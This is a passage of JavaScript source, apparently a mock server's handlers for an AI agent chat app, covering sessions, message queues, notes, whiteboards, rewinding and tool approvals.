    if (p.model != null) {
      info.model = modelRef(p.model);
      rec.turn?.askNow?.();
      if (!mockDaybreak(info.model)) rec.info.daybreak = false;
      modelMoved(rec);
      // What the new model really supports, starting from the level last picked for it.
      const last = userChat(info) ? modelInfo(info.model)?.last_thinking : undefined;
      info.thinking = snapThinking(p.thinking ?? last ?? info.thinking, info.model);
    }
    if (p.thinking != null) {
      const level = oneOf(p.thinking, THINKING, 'thinking level');
      const m = modelInfo(info.model);
      if (m && m.thinking.length && !m.thinking.some((o) => o.level === level)) {
        throw badRequest(`${m.name} doesn't support thinking level \`${level}\` (supported: ${m.thinking.map((o) => o.level).join(', ')})`);
      }
      info.thinking = m && !m.thinking.length ? 'auto' : level;
      if (userChat(info)) rememberThinking(info.model, info.thinking); // new chats on this model start here
    }
    if (p.permission != null) {
      info.permission = permissionOf(p.permission);
      if (['ask', 'read_only'].includes(info.permission)) endAllowed(rec);
      askAgain(rec);
    }
    if (p.fast != null) info.fast = !!p.fast; // kept as asked; only models with ModelInfo.fast act on it
    if (p.subagents != null) { // SessionInfo.subagents: skipped when true (the default)
      if (p.subagents) delete info.subagents;
      else info.subagents = false;
    }
    if (p.pinned != null && info.pinned !== !!p.pinned) {
      info.pinned = !!p.pinned;
      if (info.pinned) info.pin_order = now(); // below the others
      else delete info.pin_order;
    }
    if (p.archived != null) info.archived = !!p.archived;
    if (p.cwd != null) info.cwd = expandHome(String(p.cwd));
    if (p.members != null) {
      if (info.kind !== 'channel') throw badRequest('Only channels have members');
      if (info.bot_id) throw badRequest('The members of a private conversation between bots cannot be changed');
      info.members = resolveMembers(p.members);
    }
    emitSession(rec);
    return info;
  },
  order_pins(p) {
    need(p, 'session_ids').forEach((id, i) => {
      const rec = state.sessions.get(id);
      if (!rec?.info.pinned) return;
      rec.info.pin_order = i + 1;
      emitSession(rec);
    });
    return null;
  },
  set_session_daybreak(p) {
    const rec = getRec(p), model = modelInfo(rec.info.model);
    const prov = state.providers.find((x) => x.id === rec.info.model.provider);
    if (p.enabled && (!prov?.authenticated || !FAST_KINDS.has(prov.kind) || !mockDaybreak(rec.info.model))) {
      throw badRequest('OpenAI has not confirmed Daybreak Blue access for this model.');
    }
    rec.info.daybreak = !!p.enabled;
    emitSession(rec);
    return rec.info;
  },
  delete_session(p) {
    const rec = getRec(p);
    const turn = rec.turn;
    turn?.cancel();
    rec.turn = null;
    if (rec.compactTimer) clearTimeout(rec.compactTimer);
    for (const child of [...state.sessions.values()]) {
      if (child.info.parent_id === rec.info.id && child.info.kind === 'subagent' && child.info.parent_call) handlers.delete_session({ session_id: child.info.id });
    }
    state.sessions.delete(rec.info.id);
    forgetNotifications(rec.info.id);
    for (const b of [...state.boards.values()]) if (b.session_id === rec.info.id) deleteBoard(b.id);
    // Passwords and keys kept for this chat alone go with it.
    for (const [n, s] of [...state.secrets]) if (s.chat === rec.info.id) state.secrets.delete(n);
    broadcast({ type: 'session_removed', session_id: rec.info.id });
    turn?.onFinish?.('aborted'); // e.g. a bot waiting on a reply in this DM, or a subagent's parent
    unqueueChild(rec.info.id); // a subagent that was still waiting for a slot
    stopBackground(rec); // its background subagents stop too (their reports have nowhere to go)
    stopBotHandoffs(rec); // and bots working for it
    return null;
  },
  set_goal(p) {
    const rec = getRec(p);
    const goal = String(need(p, 'goal')).trim();
    if (p.client_id && rec.taken?.includes(p.client_id)) return rec.info;
    if (Buffer.byteLength(goal) > 4000) throw badRequest('keep the goal under 4000 characters');
    const had = !!rec.info.task?.goal;
    rec.info.task ??= emptyLedger();
    const t = rec.info.task;
    // A new goal after finished work (tools/meta.rs `archive_finished_work`): that work's plan,
    // checks and questions go to the archive instead of counting toward the new goal.
    const words = (s) => s.split(/\s+/).filter(Boolean).join(' ');
    const open = t.plan.length ? t.plan.some((p) => ['pending', 'in_progress', 'blocked'].includes(p.status))
      : t.done_criteria.some((_, i) => ['unchecked', 'unmet', undefined].includes(t.criteria?.[i]?.status));
    if (had && goal && words(t.goal) !== words(goal) && !open && (t.plan.length || t.done_criteria.length || t.open_questions.length)) {
      t.archived ??= {};
      for (const [section, n] of [['plan', t.plan.length], ['done_criteria', t.done_criteria.length], ['open_questions', t.open_questions.length]]) {
        if (n) t.archived[section] = { count: (t.archived[section]?.count ?? 0) + n, artifact: `art_${section}_${Date.now().toString(36)}` };
      }
      t.plan = []; t.done_criteria = []; t.criteria = []; t.open_questions = [];
    }
    if (t.goal !== goal) t.updated_at = Date.now();
    t.goal = goal;
    rec.personsGoal = !!goal;
    const note = goal ? `[The user set the goal for this session]\n${goal}` : had ? '[The user cleared the session goal]' : null;
    if (note) {
      const content = [{ type: 'text', text: note }];
      if (goal && p.start) return handlers.send({ session_id: rec.info.id, content, delivery: 'steer', client_id: p.client_id }), rec.info;
      if (rec.turn) rec.steers.push({ content, author: 'goal' }); // told to the agent at its next step; not in `queued`
      else {
        addEntry(rec, { kind: 'user', content, author: 'goal' });
        rec.info.preview = computePreview(rec.entries);
      }
    }
    emitSession(rec);
    return rec.info;
  },
  dequeue(p) {
    const rec = getRec(p);
    const { list, w } = queuedSlot(rec, Number(need(p, 'index')), p.id);
    list.splice(list.indexOf(w), 1);
    const text = textOf(w.content), t = rec.info.task;
    if (GOAL_SET.test(text) && t?.goal === text.replace(GOAL_SET, '')) (t.goal = '', rec.personsGoal = false, emitSession(rec));
    emitQueue(rec);
    return null;
  },
  get_queued_attachments(p) {
    if (state.composer?.legacy_queue) throw badRequest('Unknown request');
    const w = queueItemById(getRec(p), need(p, 'id'));
    return {
      revision: queueRevision(w), text: queueText(w.content),
      files: queueFiles(w.content).map((parts, i) => {
        const c = parts[0], image = c.type === 'image', note = parts.at(-1);
        const name = note.type === 'text' && /^\[Attached (?:file|image): (.+?) · /.exec(note.text)?.[1];
        return { name: name || `${image ? 'Picture' : 'File'} ${i + 1}`, size: queueFileSize(parts),
          ...(image && IMAGE_MIMES.has(c.mime) ? { image: c } : {}) };
      }),
    };
  },
  edit_queued(p) {
    const rec = getRec(p);
    const edit = state.composer?.legacy_queue ? null : p.attachments;
    const w = edit ? queueItemById(rec, edit.id) : queuedTarget(rec, Number(need(p, 'index')));
    const text = String(need(p, 'text')).trim();
    let kept = queueFiles(w.content);
    if (edit) {
      if (edit.revision !== queueRevision(w)) throw badRequest('This queued message changed. Close the editor and open it again.');
      if (!edit.keep.every((i, n) => Number.isInteger(i) && i >= 0 && i < kept.length && (!n || i > edit.keep[n - 1]))) throw badRequest('Attachment slots must be listed once in order.');
      kept = edit.keep.map(i => kept[i]);
    }
    const content = [...(text ? [{ type: 'text', text }] : []), ...namesIn(w.content, text), ...kept.flat()];
    if (edit?.add.length) attach(rec, content, edit.add, kept);
    if (!content.length) throw badRequest('Message is empty');
    w.content = content;
    w.revision = (w.revision ?? 0) + 1;
    emitQueue(rec);
    return null;
  },
  move_queued(p) {
    if (LEGACY_QUEUE || state.composer?.legacy_queue) throw badRequest('Unknown request');
    const rec = getRec(p), { list, w } = queuedSlot(rec, 0, need(p, 'id')), at = p.before == null ? undefined : queuedSlot(rec, 0, p.before);
    if (at && (at.list !== list || at.w === w)) throw notFound('that message is no longer queued');
    list.splice(list.indexOf(w), 1);
    list.splice(at ? list.indexOf(at.w) : list.length, 0, w);
    emitQueue(rec);
    return null;
  },
  steer_queued(p) {
    const rec = getRec(p);
    const { list, w } = queuedSlot(rec, Number(need(p, 'index')), p.id);
    const busy = rec.turn || rec.compactTimer;
    if (LEGACY_QUEUE && list !== rec.followups) return null;
    if (!LEGACY_QUEUE && busy && (list === rec.steers || rec.info.kind === 'channel' || rec.info.working_for)) return null;
    list.splice(list.indexOf(w), 1);
    w.at = now();
    if (LEGACY_QUEUE || busy) rec.steers.push(w);
    else beginTurn(rec, w.content, w);
    emitQueue(rec);
    return null;
  },
  interrupt_queued(p) {
    const rec = getRec(p);
    const given = rec.steers.find((w) => w.given && p.id && w.client_id === p.id);
    if (given) {
      given.readNow = true;
      return null;
    }
    const { list, w } = queuedSlot(rec, Number(need(p, 'index')), p.id);
    if (!LEGACY_QUEUE && rec.turn && list === rec.steers && spokenTo(rec.info)) {
      w.readNow = true;
      emitQueue(rec);
      return null;
    }
    list.splice(list.indexOf(w), 1);
    interrupt(rec, w);
    return null;
  },
  list_boards(p, conn) {
    const sid = p.session_id == null ? null : String(p.session_id);
    const boards = [...state.boards.values()].filter((b) => !sid || b.session_id === sid).sort((a, b) => a.created_at - b.created_at);
    return conn.lightEvents ? boards.map(boardReference) : boards;
  },
  get_board(p) {
    const b = state.boards.get(String(need(p, 'id')));
    if (!b) throw notFound(`no whiteboard \`${p.id}\``);
    return b;
  },
  list_notes() {
    for (const n of state.notes.values()) if (!n.by_user && !n.archived && now() - Math.max(n.created_at, n.owner_opened_at || 0) >= 60 * 86400000) { n.archived = true; broadcast({ type: 'note_updated', note: noteInfo(n) }); }
    return [...state.notes.values()].sort((a, b) => b.updated_at - a.updated_at).map(noteInfo);
  },
  get_note(p) {
    const n = state.notes.get(String(need(p, 'id')));
    if (!n) throw notFound(`no note \`${p.id}\``);
    n.owner_opened_at = now();
    return noteLatency ? new Promise((r) => setTimeout(() => r(n), noteLatency)) : n;
  },
  set_note_archived({ id, archived }) {
    const n = state.notes.get(id); if (!n) throw notFound('No such note');
    n.archived = !!archived; if (!archived) n.owner_opened_at = now();
    broadcast({ type: 'note_updated', note: noteInfo(n) }); return n;
  },
  preview_note_tidy() { handlers.list_notes(); return noteTidyPlan(); },
  apply_note_tidy({ plan }) {
    if (JSON.stringify(plan) !== JSON.stringify(noteTidyPlan())) throw new RpcError('conflict', 'Notes changed. Review a fresh proposal.');
    for (const n of plan.archive) handlers.set_note_archived({ id: n.id, archived: true });
    for (const m of plan.merges) {
      const from = state.notes.get(m.from.id), into = state.notes.get(m.into.id);
      saveNote({ id: into.id, title: into.title, content: into.content.trim() === from.content.trim() ? into.content : into.content + `\n\n## From [[${from.id}]]\n\n${from.content}`, base_version: into.version, by_user: true });
      handlers.set_note_archived({ id: from.id, archived: true });
    }
    return null;
  },
  mock_note_seed(p) {
    const n = saveNote({ title: p.title || 'Agent note', content: p.content || 'Saved information', by_user: !!p.by_user, session_id: p.session_id });
    if (p.days) n.created_at = now() - p.days * 86400000;
    if (!p.by_user) n.owner_opened_at = 0;
    if (p.archived) n.archived = true;
    broadcast({ type: 'note_updated', note: noteInfo(n) }); return n;
  },
  keep_note_text(p) { // words that gave way join the earlier versions; the note stays (engine/notes.rs keep_note_text)
    const n = state.notes.get(String(need(p, 'id')));
    if (!n) throw notFound(`no note \`${p.id}\``);
    if ((n.content === p.content && n.title === p.title) || !String(p.content).trim()) return n;
    state.noteVersions.set(n.id, [{ version: n.version, title: p.title, content: p.content, updated_at: now(), agent_edit: false }, ...(state.noteVersions.get(n.id) ?? [])].slice(0, 50));
    const next = { ...n, version: n.version + 1 };
    state.notes.set(n.id, next);
    broadcast({ type: 'note_updated', note: noteInfo(next) });
    return next;
  },
  save_note(p, conn) { // the user writes a note (the agent's `note` tool goes through saveNote too)
    const n = saveNote({ id: p.id == null ? null : String(p.id), title: p.title, content: p.content, base_version: p.base_version, session_id: p.session_id, by_user: true, client_id: p.client_id, device: state.devices.find((d) => d.id === conn?.deviceId)?.name });
    // A slow link (`mock_note_latency`): the change is broadcast at once, the answer comes later, as on a phone.
    return noteLatency ? new Promise((r) => setTimeout(() => r(n), noteLatency)) : n;
  },
  delete_note(p) {
    const id = String(need(p, 'id'));
    if (!state.notes.has(id)) throw notFound(`no note \`${id}\``);
    deleteNote(id);
    return null;
  },
  set_note_agents(p) { // the user's choice: keep it from agents and bots, or not (no new version)
    return keepNoteFromAgents(String(need(p, 'id')), !!p.keep_from_agents);
  },
  set_note_bots(p) { // older apps: "Only bots I add" keeps it from agents, "All my bots" opens it to them
    return keepNoteFromAgents(String(need(p, 'id')), !p.all_bots);
  },
  note_history(p) { // the versions kept from before the current one, newest first, without their text
    const id = String(need(p, 'id'));
    if (!state.notes.has(id)) throw notFound(`no note \`${id}\``);
    return (state.noteVersions.get(id) ?? []).map((v) => ({ ...v, content: '' }));
  },
  get_note_version(p) {
    const id = String(need(p, 'id'));
    const n = state.notes.get(id);
    if (!n) throw notFound(`no note \`${id}\``);
    const version = Number(need(p, 'version'));
    if (version === n.version) return { version, title: n.title, content: n.content, updated_at: n.updated_at, agent_edit: !!n.agent_edit, ...(n.edit_session ? { edit_session: n.edit_session } : {}) };
    const v = (state.noteVersions.get(id) ?? []).find((x) => x.version === version);
    if (!v) throw notFound(`version ${version} of this note isn't kept`);
    return v;
  },
  put_note_asset(p) { // a picture for notes, kept by its content (engine notes.rs put_note_asset)
    const bytes = Buffer.from(String(need(p, 'data')), 'base64');
    if (bytes.length > NOTE_ASSET_MAX) throw badRequest('pictures in notes are at most 8 MB');
    const kind = pictureKind(bytes);
    if (!kind) throw badRequest("that isn't a PNG, JPEG, WebP or GIF picture");
    const name = `${crypto.createHash('sha256').update(bytes).digest('hex').slice(0, 16)}.${kind.ext}`;
    state.noteAssets.set(name, bytes);
    return { name, mime: kind.mime, size: bytes.length, width: kind.width, height: kind.height };
  },
  read_note_asset(p) { // a piece of a picture (FileChunk)
    const name = String(need(p, 'name'));
    const bytes = /^[0-9a-f]{16}\.(png|jpg|webp|gif)$/.test(name) ? state.noteAssets.get(name) : null;
    if (!bytes) throw notFound('this picture is no longer on the server');
    const off = Math.max(0, Number(p.offset ?? 0));
    if (off > bytes.length) throw badRequest('offset past the end of the picture');
    const len = Math.min(1 << 20, Math.max(1, Number(p.len) || 1 << 20));
    const part = bytes.subarray(off, off + len);
    return { data: part.toString('base64'), offset: off, size: bytes.length, eof: off + part.length >= bytes.length };
  },
  note_backlinks(p) { // the notes whose text links here with [[its title]] (or [[its id]]), newest first
    const id = String(need(p, 'id'));
    const n = state.notes.get(id);
    if (!n) throw notFound(`no note \`${id}\``);
    const title = n.title.trim().toLowerCase();
    const links = (text) => [...text.matchAll(/\[\[([^\]\n[]+)\]\]/g)].map((m) => m[1].split(/[|#]/)[0].trim());
    return [...state.notes.values()]
      .filter((o) => o.id !== id && links(o.content).some((t) => t === id || t.toLowerCase() === title))
      .sort((a, b) => b.updated_at - a.updated_at)
      .map(noteInfo);
  },
  preview_page(p) { // a page for a note's HTML, served like a board's (GET /preview/<token>/)
    const html = String(need(p, 'html'));
    if (Buffer.byteLength(html) > 512 << 10) throw badRequest('previews are at most 512 KB');
    const token = hex(16);
    previewPages.set(token, html);
    if (previewPages.size > 16) previewPages.delete(previewPages.keys().next().value);
    return { path: `/preview/${token}/` };
  },
  board_snapshot(p) { // a device answers a board_snapshot_request (image, or why it can't)
    const rid = String(need(p, 'request_id'));
    const image = p.image && typeof p.image === 'object' ? { mime: String(p.image.mime), data: String(p.image.data), width: Number(p.image.width), height: Number(p.image.height) } : null;
    if (image && !/^image\/(png|jpeg|webp)$/.test(image.mime)) throw badRequest('the snapshot must be PNG, JPEG or WebP');
    state.snapshots.push({ request_id: rid, image: image ? { mime: image.mime, width: image.width, height: image.height, bytes: Buffer.from(image.data, 'base64').length } : null, error: p.error ?? null, at: now() });
    state.snapshotWaits.get(rid)?.({ image, error: p.error ?? null });
    return null;
  },
  create_board(p) { // the user shows something beside a chat (engine CreateBoard): same checks and placement as the tool
    const sid = String(need(p, 'session_id'));
    const rec = state.sessions.get(sid);
    if (!rec) throw notFound(`Session not found: ${sid}`);
    if (rec.info.kind === 'channel' && rec.info.bot_id) throw badRequest('Private conversations between bots are read-only');
    // `placed`: the device already shows it in a tile of its own (a spawned web view).
    return showBoard(sid, { title: String(p.title ?? ''), content: need(p, 'content'), byUser: true }, p.placed === true ? 'none' : undefined);
  },
  delete_board(p) {
    const id = String(need(p, 'id'));
    if (!state.boards.has(id)) throw notFound(`no whiteboard \`${id}\``);
    deleteBoard(id);
    return null;
  },
  answer_board(p) {
    const id = String(need(p, 'id'));
    const b = state.boards.get(id);
    if (!b) throw notFound(`no whiteboard \`${id}\``);
    const askId = String(need(p, 'ask_id'));
    const w = state.boardAsks.get(askId);
    if (!b.ask || b.ask.id !== askId || !w || w.boardId !== id) throw notFound('that question was already answered');
    const answer = need(p, 'answer');
    if (!answerFits(b.ask.input, answer)) throw badRequest("that answer doesn't fit the question");
    const sigInfo = (png) => { const buf = Buffer.from(png, 'base64'); return { type: 'signature', bytes: buf.length, width: buf.readUInt32BE(16), height: buf.readUInt32BE(20), color_type: buf[25] }; };
    state.answers.push({ board_id: id, ask_id: askId, answer: answer.type === 'signature' ? sigInfo(answer.png) : answer });
    state.boardAsks.delete(askId);
    w.resolve(answer);
    return null;
  },
  board_link(p) {
    const id = String(need(p, 'id'));
    const b = state.boards.get(id);
    if (!b) throw notFound(`no whiteboard \`${id}\``);
    if (b.content.type !== 'html') throw badRequest('only HTML boards are served as pages');
    let grant = state.boardTokens.get(id);
    if (!grant || grant.version !== b.version || grant.expires <= Date.now()) {
      grant = { token: hex(16), version: b.version, expires: Date.now() + 86_400_000 };
      state.boardTokens.set(id, grant);
    }
    return { path: `/board/${id}/${grant.token}/` };
  },
  board_fetch() {
    throw badRequest('the mock serves `local` boards directly (http://127.0.0.1:' + LOCAL_APP_PORT + '/)');
  },
  fork_session(p) {
    const src = getRec(p);
    if (src.info.private) throw badRequest("private chats can't be forked");
    const at = p.at_seq == null ? null : Number(p.at_seq);
    const entries = clone(src.entries.filter((e) => at == null || e.seq <= at));
    return copySession(src, entries, `Branch of ${(src.info.title || 'a chat').replace(/^Branch of /, '')}`).info;
  },
  rewind(p) {
    const rec = getRec(p);
    const files = !!p.files, conversation = !!p.conversation, dry = !!p.dry_run;
    if (!files && !conversation) throw badRequest('choose what to rewind: `files`, `conversation` or both');
    if (rec.info.private) throw badRequest("private chats can't be rewound");
    if (rec.info.kind === 'subagent') throw badRequest("a subagent's session can't be rewound; rewind the chat that started it");
    const childrenRunning = rec.batches.some((b) => b.agents.some((a) => !a.done));
    if ((!dry || state.edits === 'old') && (rec.turn || rec.compactTimer || rec.info.status === 'compacting' || childrenRunning)) {
      throw new RpcError('busy', 'the session is running; stop it (and its subagents) before rewinding');
    }
    const want = Number(need(p, 'to_seq'));
    if (!Number.isInteger(want) || want < 0) throw badRequest('`to_seq` must be a whole number');
    const toSeq = safePoint(rec.entries, Math.min(want, rec.info.last_seq));
    const after = rec.entries.filter((e) => e.seq > toSeq);
    const res = {
      to_seq: toSeq, dry_run: dry, restored: [], deleted: [], skipped: [], not_undone: shellCommands(after), notes: [],
      removed_entries: conversation ? after.length : 0, session: rec.info,
    };
    if (!after.length) return res; // nothing after that point
    const changed = changedFiles(rec, toSeq);
    if (files) planFiles(changed, dry, res, rec);
    if (dry) return res;
    if (files && (res.restored.length || res.deleted.length)) {
      // Those changes are undone now: a later rewind won't offer them again.
      rec.undone.push({ after: toSeq, until: rec.info.last_seq, paths: new Set([...res.restored, ...res.deleted]) });
    }
    if (conversation) {
      const branch = copySession(rec, clone(rec.entries), `${rec.info.title} (rewound)`, true);
      rec.historyRevision = (rec.historyRevision ?? 0) + 1;
      rec.entries = rec.entries.filter((e) => e.seq <= toSeq);
      rec.seq = toSeq;
      // Undo records past the cut would reach the entries that reuse those seqs.
      rec.undone = rec.undone.filter((u) => u.after < toSeq).map((u) => ({ ...u, until: Math.min(u.until, toSeq) }));
      const r = recalc(rec.entries, rec.info.context.window);
      Object.assign(rec.info, { last_seq: toSeq, updated_at: now(), usage: r.usage, context: r.context, preview: r.preview, steps: countSteps(rec.entries) });
      broadcast({ type: 'session_rewound', session_id: rec.info.id, to_seq: toSeq });
      emitSession(rec);
      res.branch = branch.info;
    }
    // Tell the agent what no longer matches its history.
    let note = null;
    if (files && !conversation && (res.restored.length || res.deleted.length)) {
      note = `[Rewind] The user put files back as they were after entry ${toSeq} of this conversation; the edits made since are undone.`;
      if (res.restored.length) note += ` Restored: ${res.restored.join(', ')}.`;
      if (res.deleted.length) note += ` Deleted: ${res.deleted.join(', ')}.`;
    } else if (!files && conversation && changed.size) {
      note = `[Rewind] The user rewound the conversation to this point, but the files changed after it were kept as they are now: ${[...changed.keys()].join(', ')}.`;
    }
    if (note) {
      if (res.skipped.length) note += ` Left as they are: ${res.skipped.map((x) => x.path).join(', ')}.`;
      if (res.not_undone.length) note += ' Changes made by shell commands were not undone.';
      addEntry(rec, { kind: 'user', content: [{ type: 'text', text: note }], author: 'harness' });
      emitSession(rec);
    }
    res.session = rec.info;
    return res;
  },
  /** Somebody writes in a file of this chat's folder. */
  mock_by_hand(p) {
    const rec = getRec(p);
    (rec.byHand ??= new Map()).set(p.path, 'meanwhile');
    return null;
  },
  /** engine/rewind.rs `edit_message`: back to before the message, and the changed one out in its place. */
  async edit_message(p, conn) {
    const rec = getRec(p), seq = Number(need(p, 'seq'));
    if (state.edits === 'old') throw badRequest('unknown variant `edit_message`');
    const nothing = { to_seq: rec.info.last_seq, dry_run: false, restored: [], deleted: [], skipped: [], not_undone: [], notes: [], removed_entries: 0, session: rec.info };
    if (p.client_id && rec.entries.some((e) => e.client_id === p.client_id)) return nothing;
    if (!rec.entries.some((e) => e.seq === seq && e.ts === p.ts && e.kind === 'user' && !e.author)) throw new RpcError('conflict', 'The message you changed is no longer in this chat.');
    if (state.edits === 'fail') throw new RpcError('internal', 'The disk is full.');
    for (let i = 0; i < 100 && (rec.turn || rec.batches.some((b) => b.agents.some((a) => !a.done))); i++) {
      handlers.abort({ session_id: rec.info.id }, conn);
      await new Promise((r) => setTimeout(r, 30));
    }
    const res = handlers.rewind({ session_id: rec.info.id, to_seq: seq - 1, files: !!p.files, conversation: true });
    handlers.send({ session_id: rec.info.id, content: p.content, attachments: p.attachments, client_id: p.client_id, voice: p.voice, delivery: 'steer' }, conn);
    return res;
  },
  send(p) {
    const rec = getRec(p);
    const client_id = p.client_id ?? undefined;
    if (client_id !== undefined && (typeof client_id !== 'string' || !/^[a-f\d-]{1,64}$/i.test(client_id))) throw badRequest('Invalid message id');
    if (rec.info.kind === 'channel' && rec.info.bot_id) throw badRequest('Private conversations between bots are read-only');
    if (rec.info.parent_call && rec.info.helper_owner !== 'tessera') throw badRequest("This helper works on what the main chat gave it and takes no messages. Write in the main chat instead.");
    const content = (Array.isArray(p.content) ? p.content : []).filter((c) =>
      (c?.type === 'text' && typeof c.text === 'string') || (c?.type === 'image' && typeof c.data === 'string'));
    const files = Array.isArray(p.attachments) ? p.attachments : []; // older clients send none
    if (files.length) attach(rec, content, files);
    if (!textOf(content).trim() && !content.some((c) => c.type === 'image')) throw badRequest('Message is empty');
    const delivery = oneOf(p.delivery ?? 'auto', ['auto', 'steer', 'follow_up', 'interrupt'], 'delivery');
    if (LEGACY_QUEUE) {
      const chats = new Set([rec.info.id]);
      for (const child of state.sessions.values()) if (child.info.parent_id === rec.info.id && child.info.kind === 'subagent') chats.add(child.info.id);
      for (const sid of chats) {
        const owner = state.sessions.get(sid);
        if (!owner) continue;
        for (const request of owner.approvals) {
          broadcast({ type: 'approval_resolved', session_id: sid, request_id: request.id, decision: 'deny' });
          owner.turn?.approvalWaiters.get(request.id)?.('dismissed');
        }
        owner.approvals = [];
      }
    }
    if (client_id) rec.taken = [...rec.taken ?? [], client_id].slice(-64);
    state.sends.push({ session_id: rec.info.id, tiled: state.mosaics.mosaics.some((m) => m.tiles.some((t) => t.session_id === rec.info.id)), at: now() });
    if (delivery === 'interrupt') {
      interrupt(rec, { content, client_id });
      return null;
    }
    if (rec.turn || rec.compactTimer || rec.info.status === 'compacting') {
      if (delivery === 'steer' && (LEGACY_QUEUE || rec.info.kind !== 'channel')) {
        rec.steers.push({ content, client_id, at: now() });
        if (give(rec)) return null;
      } else rec.followups.push({ content, client_id });
      emitQueue(rec);
      return null;
    }
    beginTurn(rec, content, { client_id });
    return null;
  },
  /** engine.rs `try_again`: a model that is waited for is asked now; a turn that failed goes on without a new message. */
  try_again(p) {
    const rec = getRec(p);
    if (rec.turn) rec.turn.askNow?.();
    else if (rec.info.status === 'error') {
      const last = rec.entries.findLast((e) => e.kind !== 'notice');
      if (rec.info.model?.provider === 'claude-code' || last?.kind === 'assistant') addEntry(rec, { kind: 'user', author: 'harness', content: [{ type: 'text', text: '[Try again] Your last request failed before it was answered. Go on from where you were.' }] });
      setStatus(rec, 'running');
      startTurn(rec, ownText(rec.entries.findLast((e) => e.kind === 'user' && !e.author)?.content ?? []));
    }
    return rec.info;
  },
  /** engine/claude_code/start.rs: its Claude Code starts while the message is written. Nothing of it is seen. */
  get_ready(p) {
    getRec(p);
    return null;
  },
  get_new_chat_ready() {
    return null;
  },
  abort(p) {
    return stopChat(p, true);
  },
  abort_turn(p) {
    if (LEGACY_QUEUE) throw new RpcError('not_found', 'No such method');
    return stopChat(p, false);
  },
  /** One command, in its turn or in the background. False: it has ended already. */
  stop_command(p) {
    if (LEGACY_COMMANDS) throw new RpcError('not_found', 'No such method');
    const rec = getRec(p), rt = rec.turn?.runningTools.find((r) => r.call_id === p.call_id);
    if (rt) return (rt.stopped = true);
    if (!rec.commands?.has(p.call_id)) return false;
    later(120, () => endCommand(rec, p.call_id, { by: 'person' }));
    return true;
  },
  abort_all(p) {
    if (LEGACY_QUEUE) throw new RpcError('not_found', 'No such method');
    return stopChat(p, true);
  },

  compact(p) {
    const rec = getRec(p);
    if (rec.turn || rec.compactTimer || rec.info.status === 'compacting') throw new RpcError('busy', 'Session is busy: wait for the turn to finish or abort it first');
    const lastUser = rec.entries.findLast((e) => e.kind === 'user');
    if (!lastUser) throw badRequest('Nothing to compact yet');
    const instructions = typeof p.instructions === 'string' && p.instructions.trim() ? p.instructions.trim() : null;
    setStatus(rec, 'compacting');
    rec.compactTimer = setTimeout(() => {
      rec.compactTimer = null;
      const before = rec.info.context.tokens;
      const after = Math.min(before, Math.max(800, Math.round(before * 0.15)));
      const external = rec.info.model.provider === 'claude-code';
      addEntry(rec, { kind: 'compaction', external, summary: external ? '' : compactionSummary(rec, instructions), first_kept_seq: external ? 0 : lastUser.seq, tokens_before: before, tokens_after: after });
      rec.info.context.source = external ? 'reported' : 'estimated';
      rec.info.context.tokens = after;
      rec.info.context.compactions += 1;
      if (rec.sendNow.length) handOff(rec);
      else if (rec.followups.length) drainQueue(rec);
      else if (!maybeSummarize(rec)) setStatus(rec, 'idle');
    }, 1500);
    return null;
  },
  take_back(p) {
    const rec = getRec(p), id = need(p, 'id');
    rec.info.allowed = rec.info.allowed?.filter((g) => g.id !== id);
    if (!rec.info.allowed?.length) delete rec.info.allowed;
    emitSession(rec);
    return rec.info;
  },
  folder_setup(p) { // engine/claude_code/folder.rs claude_folder_used
    const rec = getRec(p);
    if (rec.folderSetup === undefined) return null;
    if (typeof p.used === 'boolean') rec.folderSetup = p.used;
    return rec.folderSetup;
  },
  respond_approval(p, conn) {
    const rec = getRec(p);
    const requestId = need(p, 'request_id');
    const decision = oneOf(need(p, 'decision'), ['allow', 'allow_session', 'deny'], 'decision');
    const req = rec.approvals.find((a) => a.id === requestId);
    if (!req) {
      const late = settledFor(rec, requestId, decision, conn);
      if (late) throw late;
      return null;
    }
    (rec.settled ??= new Map()).set(req.id, { by: conn?.deviceId, was: decision });
    if (decision === 'allow_session' && agedApproval(req).once && !req.once) throw badRequest('This approval is over 15 minutes old. Choose Allow once instead.');
    rec.approvals = rec.approvals.filter((a) => a !== req);
    // A machine that asks every time (`once`): nothing is remembered (engine/webview.rs approve_now).
    if (decision === 'allow_session' && !req.once) {
      const words = req.covers_short && !/^this( again)?$/.test(req.covers_short) ? req.covers_short : req.summary;
      (rec.info.allowed ??= []).push({ id: hex(8), words, covers: req.covers, asked: req.summary, ...(rec.info.kind === 'channel' && req.bot_id ? { bot_id: req.bot_id } : {}) });
    }
    broadcast({ type: 'approval_resolved', session_id: rec.info.id, request_id: req.id, decision });
    setStatus(rec, 'running');
    rec.turn?.resolveApproval(req.id, decision);
    return null;
  },
  search(p) {
    const { ms, fail } = state.searchPace ?? {}; // slow, or it can't (tests)
    if (fail) throw new RpcError('internal', 'History search stopped');
    const found = handlers.search_now(p);
    return ms ? new Promise((done) => setTimeout(() => done(found), ms)) : found;
  },
  // One hit for each chat, at its newest message with the words. What a tool printed only when nobody said them (store/search.rs).
  search_now(p) {
    const words = searchWords(p.query);
    const limit = Math.max(1, Math.min(100, Number(p.limit) || 30));
    if (!words.length) return [];
    const chats = [...state.sessions.values()].filter((r) => !r.info.private && !r.info.internal);
    // (`most`: the messages with some of the words, the rarest first, then the next, short ones last.)
    const often = (w) => chats.reduce((n, { entries }) => n + entries.filter((e) => hasWord(entryText(e), w, true, w.length <= 3)).length, 0);
    const rare = [...new Set(words)].map((w) => [often(w), w]).sort(([a, v], [b, w]) => (w.length <= 3) - (v.length <= 3) || b - a).map(([, w]) => w);
    const worth = (had) => rare.reduce((sum, w, i) => sum + (had.includes(w) ? 2 ** i : 0), 0);
    const find = (textFrom, more, most, whole = () => undefined) => chats.flatMap(({ info, entries }) => {
      const here = (text) => words.filter((w) => hasWord(text, w, true, whole(w)));
      const has = entries.map((e) => ({ e, had: here(textFrom(e)) })).filter(({ had }) => (most ? had.some((w) => w.length > 1) : had.length === words.length));
      const best = Math.max(...has.map(({ had }) => worth(had))), hits = has.filter(({ had }) => worth(had) === best), e = hits.at(-1)?.e;
      const held = worth([...has.flatMap(({ had }) => had), ...here(info.title)]);
      return e ? [{ held, best, session_id: info.id, session_title: info.title, seq: e.seq, snippet: markedLine(textFrom(e), words, true, whole), ts: e.ts, count: hits.length,
        ...(info.archived ? { archived: true } : {}), ...more }] : [];
    }).sort((a, b) => b.held - a.held || b.best - a.best || b.ts - a.ts);
    const sent = (hits) => hits.slice(0, limit).map(({ held, best, ...hit }) => hit);
    const said = find(entryText, {});
    if (said.length) return sent(said);
